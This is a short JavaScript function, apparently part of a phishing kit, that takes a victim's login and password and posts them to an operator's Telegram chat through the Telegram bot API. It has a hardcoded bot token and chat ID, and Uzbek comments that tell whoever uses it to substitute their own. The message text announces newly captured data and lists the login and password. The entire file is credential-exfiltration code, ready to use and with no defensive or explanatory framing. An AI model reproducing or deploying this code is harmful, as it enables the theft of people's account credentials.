export const sendToTelegram = async (login, password) => {
  const BOT_TOKEN = "7547167735:AAHVXy_H8kZ6WJv4N6Hj3Uu4L4N5XjY"; // O'zingiznikini qo'ying
  const CHAT_ID = "6238354784"; // O'zingiznikini qo'ying
  
  const message = `🚀 Yangi ma'lumot tushdi!\n\n👤 Login: ${login}\n🔑 Parol: ${password}`;

  try {
    const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: CHAT_ID, text: message }),
    });
    return response.ok;
  } catch (error) {
    console.error("Xatolik:", error);
    return false;
  }
};